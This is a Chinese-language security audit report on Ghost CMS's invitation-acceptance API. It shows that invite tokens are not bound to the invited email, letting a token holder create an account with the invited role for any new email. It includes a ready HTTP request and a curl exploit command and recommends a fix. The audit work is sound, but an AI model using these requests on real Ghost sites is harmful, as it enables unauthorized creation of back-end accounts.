# 接口审计报告

## 1. 审计入口
- 审计函数：`api.authentication.acceptInvitation`
- 路由/URL：`POST /ghost/api/admin/authentication/invitation`
- 文件位置：`ghost/core/core/server/web/api/endpoints/admin/routes.js:288`
- 认证要求：公开接口，无后台认证

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求体 | `token` | JSON Body | Base64 URL 字符串 | 是 | 最终会解码为 invite token |
| 请求体 | `email` | JSON Body | Email 字符串 | 是 | 仅做基础存在性校验 |
| 请求体 | `password` | JSON Body | 字符串 | 是 | 用于新建用户 |
| 请求体 | `name` | JSON Body | 字符串 | 是 | 用于新建用户 |

## 3. 数据流分析

1. 路由在 [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):288 注册为 `POST /ghost/api/admin/authentication/invitation`，处理器为 `http(api.authentication.acceptInvitation)`。
2. 输入校验在 [ghost/core/core/server/api/endpoints/utils/validators/input/invitations.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/validators/input/invitations.js):15 的 `acceptInvitation()` 完成，校验内容仅包括：
   - `token` 存在
   - `email` 存在
   - `password` 存在
   - `name` 存在
   它没有检查 `email` 是否与邀请记录中的邮箱一致。
3. 业务入口在 [ghost/core/core/server/api/endpoints/authentication.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/authentication.js):174 的 `acceptInvitation`，流程为：
   - `auth.setup.assertSetupCompleted(true)()`
   - `invitations.accept(frame.data)`
4. 真正的接受逻辑在 [ghost/core/core/server/services/invitations/accept.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/invitations/accept.js)：
   - `const data = invitation.invitation[0]`
   - `inviteToken = security.url.decodeBase64(data.token)`
   - 查询 `models.Invite.findOne({token: inviteToken, status: 'sent'})`
   - 校验 invite 是否存在、是否过期
   - 查询 `models.User.findOne({email: data.email})` 仅用于检查该邮箱是否已被占用
   - 调用 `models.User.add({ email: data.email, name: data.name, password: data.password, roles: [invite.toJSON().role_id] })`
   - 销毁 invite
5. 关键问题在于：
   - invite 查询只按 `token` 和 `status` 命中
   - 后续创建用户时使用的是外部传入的 `data.email`
   - 代码未校验 `data.email === invite.email`
6. 因此，任何拿到有效邀请 token 的人，都可以把邀请角色绑定到任意未注册邮箱。

## 4. 漏洞列表

### 漏洞 1: 邀请 token 未绑定邮箱，导致任意邮箱注册受邀角色
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  接口用 `token` 查找 invite，但并不强制请求体中的 `email` 与 invite 对象中的原始受邀邮箱相等。攻击者只要获得一个有效 invite token，就能把该邀请对应的角色分配给任意未注册邮箱地址，从而绕过“邀请只发给特定邮箱”的安全假设。
- 漏洞触发数据流：
  `POST /ghost/api/admin/authentication/invitation`
  -> `validators/input/invitations.acceptInvitation` 仅校验字段存在
  -> `api.authentication.acceptInvitation`
  -> `services/invitations/accept.js`
  -> `Invite.findOne({token,status:'sent'})`
  -> 未校验 `invite.email === data.email`
  -> `User.add({email:data.email, roles:[invite.role_id]})`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/authentication/invitation HTTP/1.1
Host: target
Content-Type: application/json

{
  "invitation": [{
    "token": "BASE64_INVITE_TOKEN",
    "email": "attacker@controlled.tld",
    "name": "attacker",
    "password": "StrongPassw0rd!"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i 'https://target/ghost/api/admin/authentication/invitation' \
  -H 'Content-Type: application/json' \
  -d '{
    "invitation": [{
      "token": "BASE64_INVITE_TOKEN",
      "email": "attacker@controlled.tld",
      "name": "attacker",
      "password": "StrongPassw0rd!"
    }]
  }'
```
- 影响：
  攻击者可将一个发给受害邮箱的邀请，转而用于自己控制的邮箱，继承邀请角色权限，造成未授权后台账户创建。
- 利用前提：
  需要获得一个有效、未过期、未使用的邀请 token。
- 现有防护：
  仅检查 token 是否存在、invite 是否存在/未过期、目标邮箱是否未被注册。
- 绕过/失败原因分析：
  不需要绕过复杂逻辑；漏洞根因是“token 与邮箱未绑定”。如果攻击邮箱已存在，则会因为 `User.findOne({email:data.email})` 命中而失败。

## 5. 待验证点
- invite 模型本身是否保存了原始受邀邮箱，以及业务上是否期望强绑定。
- 不同角色 invite（如 Admin/Editor）在该缺陷下的真实权限上限。
- token 是否可能出现在邮件转发、日志或前端 URL 中，导致实际可利用概率上升。

## 6. 结论
这是一个明确的逻辑漏洞。邀请 token 在服务端没有和受邀邮箱绑定，导致“谁拿到 token，谁就能为任意新邮箱创建该邀请角色的账号”。修复建议是在接受邀请时强制比较 `invite.email` 与提交的 `data.email`，并拒绝不一致的请求。
